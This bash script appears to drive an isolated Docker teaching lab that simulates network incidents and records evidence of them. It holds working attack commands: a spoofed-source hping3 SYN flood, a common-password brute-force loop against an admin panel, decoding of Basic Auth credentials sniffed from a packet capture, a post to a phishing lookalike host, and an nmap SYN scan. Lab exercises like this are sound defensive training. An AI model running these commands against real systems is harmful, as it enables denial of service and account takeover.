#!/bin/bash
# Reproduces the network scenarios. Everything stays inside the isolated "lab" network.
set -euo pipefail
cd "$(dirname "$0")/../.."
c() { docker compose exec -T "$@"; }
ws() { c workstation sh -c "$1" 2>&1 || true; }
probe() { c probe sh -c "$1" 2>&1 || true; }
say() { printf '\n# %s\n' "$*"; }
show() { printf '%s$ %s\n' "$1" "$2"; case $1 in probe) probe "$2" ;; web) c sensor sh -c "$2" 2>&1 || true ;; *) ws "$2" ;; esac; }
capture() { # service file filter
  docker compose exec -d "$1" sh -c "tcpdump -i eth0 -nn -U -Z root -w /captures/$2 '$3' 2>/dev/null"; sleep 1.5; }
stop() { sleep 1; c "$1" pkill -INT tcpdump || true; sleep 0.5; }

browse() {
  capture workstation 01-browse.pcap "port 53 or port 80"
  { say "Name resolution and first request"
    show ws-010 "dig @10.20.0.53 +noall +answer +stats shop.brisa.example | grep -v WHEN"
    show ws-010 "curl -s -o /dev/null -w 'HTTP %{http_code}, %{size_download} bytes from %{remote_ip}:%{remote_port}\n' http://shop.brisa.example/"
  } > evidence/6.1-browse.txt
  stop workstation
  { say "Interfaces available for capture"
    show ws-010 "ip -4 -brief address"
    show ws-010 "tcpdump -D | head -4"
    say "Contents of the capture"
    show ws-010 "tcpdump -nn -r /captures/01-browse.pcap 2>/dev/null"
    say "Headers of the first two packets"
    show ws-010 "tcpdump -nn -v -c 2 -r /captures/01-browse.pcap 2>/dev/null"
    say "Request in hexadecimal and ASCII"
    show ws-010 "tcpdump -nn -X -r /captures/01-browse.pcap 'tcp port 80 and tcp[tcpflags] & tcp-push != 0 and src host 10.20.0.10' 2>/dev/null"
  } >> evidence/6.1-browse.txt
}

dns_failure() {
  docker compose exec -T dns pkill dnsmasq || true
  docker compose stop -t 1 dns >/dev/null 2>&1
  # The host is up again, but nothing listens on port 53.
  docker compose run -d --rm --name security-lab-dns-down --use-aliases dns sleep 120 >/dev/null 2>&1
  capture workstation 02-dns-failure.pcap "udp port 53 or icmp"
  { say "Symptom reported by users"
    show ws-010 "curl -sS --max-time 8 http://shop.brisa.example/"
    show ws-010 "dig @10.20.0.53 +tries=2 +time=1 shop.brisa.example | grep -v '^\$'"
    show ws-010 "ping -c 2 10.20.0.53 | tail -3"
    show ws-010 "curl -s -o /dev/null -w 'HTTP %{http_code} using the address\n' http://10.20.0.80/"
  } > evidence/2.1-dns-failure.txt
  stop workstation
  { say "Captured traffic"
    show ws-010 "tcpdump -nn -r /captures/02-dns-failure.pcap 'port 53 or icmp[icmptype] == icmp-unreach' 2>/dev/null | head -8"
  } >> evidence/2.1-dns-failure.txt
  docker rm -f security-lab-dns-down >/dev/null 2>&1 || true
  docker compose up -d dns >/dev/null 2>&1; sleep 1
  { say "After starting the service again"
    show ws-010 "dig +short shop.brisa.example"
    show ws-010 "curl -s -o /dev/null -w 'HTTP %{http_code}\n' http://shop.brisa.example/"
  } >> evidence/2.1-dns-failure.txt
}

syn_flood() {
  flood() { docker compose exec -d probe sh -c "hping3 -q -S -p 80 -a 10.20.0.200 -i u6000 -c 1500 10.20.0.80 >/dev/null 2>&1"; sleep 2; }
  measure() { # container prompt
    echo "$2\$ curl http://10.20.0.80/   (three requests)"
    c "$1" sh -c 'for i in 1 2 3; do curl -s -o /dev/null --max-time 2 -w "%{http_code} %{time_total}s\n" http://10.20.0.80/; done' || true; }
  SYNCOOKIES=0 docker compose up -d --force-recreate web sensor >/dev/null 2>&1; sleep 2
  capture sensor 03-syn-flood.pcap "tcp port 80"
  { say "Before the test: a workstation that uses the shop every day"
    measure workstation ws-010
    say "During the flood: SYN packets from an address that never answers"
    flood
    show web "ss -Htn state syn-recv | wc -l"
    show web "ss -Htn state syn-recv | head -3"
    measure customer customer
    measure workstation ws-010
    show web "nstat -az TcpExtTCPReqQFullDrop TcpExtListenDrops | tail -2"
  } > evidence/2.2-syn-flood.txt
  c probe pkill hping3 || true
  stop sensor
  { say "Captured traffic: packets per sender"
    show web "tcpdump -nn -r /captures/03-syn-flood.pcap 2>/dev/null | awk '{print \$3}' | cut -d. -f1-4 | sort | uniq -c | sort -rn"
    show web "tcpdump -nn -r /captures/03-syn-flood.pcap 'src host 10.20.0.200' 2>/dev/null | head -4"
    show web "tcpdump -nn -r /captures/03-syn-flood.pcap 'src host 10.20.0.11' 2>/dev/null | cut -c1-100 | head -4"
  } >> evidence/2.2-syn-flood.txt
  SYNCOOKIES=1 docker compose up -d --force-recreate web sensor >/dev/null 2>&1; sleep 2
  { say "Same test with SYN cookies enabled"
    show web "sysctl net.ipv4.tcp_syncookies"
    flood
    measure customer customer
    show web "nstat -az TcpExtSyncookiesSent TcpExtSyncookiesRecv | tail -2"
  } >> evidence/2.2-syn-flood.txt
  c probe pkill hping3 || true
}

admin_panel() {
  c sensor sh -c 'printf "admin:%s\n" "$(openssl passwd -apr1 admin2024)" > /secrets/admin.htpasswd; chmod 644 /secrets/admin.htpasswd'
  c web sh -c ': > /var/log/nginx/shop.log'
  capture sensor 04-admin-panel.pcap "tcp port 80"
  local try='for p in 123456 password brisa admin outdoor admin123 admin2024; do printf "%-10s " $p; curl -s -k -o /dev/null --max-time 3 -w "%{http_code}\n" -u admin:$p URL; done'
  { say "Seven common passwords against the panel, without any limit"
    echo 'probe$ for p in ...; do curl -u admin:$p http://shop.brisa.example/admin/; done'
    probe "${try/URL/http://shop.brisa.example/admin/}"
    say "Access log of the web server"
    echo 'web$ tail -3 /var/log/nginx/shop.log'; c web tail -3 /var/log/nginx/shop.log
  } > evidence/2.3-admin-panel.txt
  stop sensor
  { say "The password can be read in the captured traffic"
    show web "tcpdump -nn -A -r /captures/04-admin-panel.pcap 2>/dev/null | grep 'Authorization: Basic' | tail -1"
    show web "tcpdump -nn -A -r /captures/04-admin-panel.pcap 2>/dev/null | grep 'Authorization: Basic' | tail -1 | tr -d '\r' | awk '{print \$3}' | base64 -d; echo"
  } >> evidence/2.3-admin-panel.txt
  local new; new=$(openssl rand -hex 16)
  c sensor sh -c "openssl req -x509 -newkey rsa:2048 -nodes -days 30 -subj /CN=shop.brisa.example -keyout /secrets/shop.key -out /secrets/shop.crt 2>/dev/null
    echo ops-nvidal:\$(openssl passwd -apr1 $new) > /secrets/admin.htpasswd; chmod 644 /secrets/admin.htpasswd"
  c web sh -c 'sed "s#/etc/nginx/conf.d/\*.conf#/etc/nginx/site-hardened.conf#" /etc/nginx/nginx.conf > /tmp/nginx.conf && nginx -c /tmp/nginx.conf -s reload -q 2>/dev/null; cat /tmp/nginx.conf > /etc/nginx/nginx.conf; nginx -t -q && nginx -s reload'; sleep 1
  { say "After hardening"
    show probe "curl -s -o /dev/null -w '%{http_code} -> %{redirect_url}\n' http://shop.brisa.example/admin/"
    echo 'probe$ for p in ...; do curl -k -u admin:$p https://shop.brisa.example/admin/; done'
    probe "${try/URL/https://shop.brisa.example/admin/}"
    say "Rate limit seen from the authorised workstation"
    echo 'ws-010$ for p in ...; do curl -k -u admin:$p https://shop.brisa.example/admin/; done'
    ws "${try/URL/https://shop.brisa.example/admin/}"
    sleep 11
    say "Authorised administrator with the new account"
    echo 'ws-010$ curl -k -u ops-nvidal:****** https://shop.brisa.example/admin/'
    ws "curl -s -k -o /dev/null -w '%{http_code}\n' -u 'ops-nvidal:$new' https://shop.brisa.example/admin/"
  } >> evidence/2.3-admin-panel.txt
}

suspicious() {
  capture workstation 05-suspicious.pcap "port 53 or tcp"
  { say "Activity generated for the detection exercise"
    show ws-010 "curl -s -o /dev/null -w '%{http_code}\n' http://shop.brisa.example/"
    show ws-010 "curl -s -o /dev/null -w '%{http_code}\n' http://signin.brisa-support.example/"
    show ws-010 "curl -s -d 'user=nvidal&pass=example-only' http://signin.brisa-support.example/verify"
    show ws-010 "curl -s -o /dev/null -w '%{http_code}\n' http://signin.brisa-support.example/files/update.exe"
    show probe "nmap -Pn -n -sS -p 1-200 --max-retries 0 10.20.0.10 | tail -3"
  } > evidence/7.1-activity.txt
  stop workstation
}

mkdir -p evidence captures
if [ $# -eq 0 ]; then set -- browse dns_failure syn_flood admin_panel suspicious; fi
docker compose up -d dns web lure workstation customer probe sensor >/dev/null 2>&1
for s in "$@"; do "$s"; echo "done: $s"; done
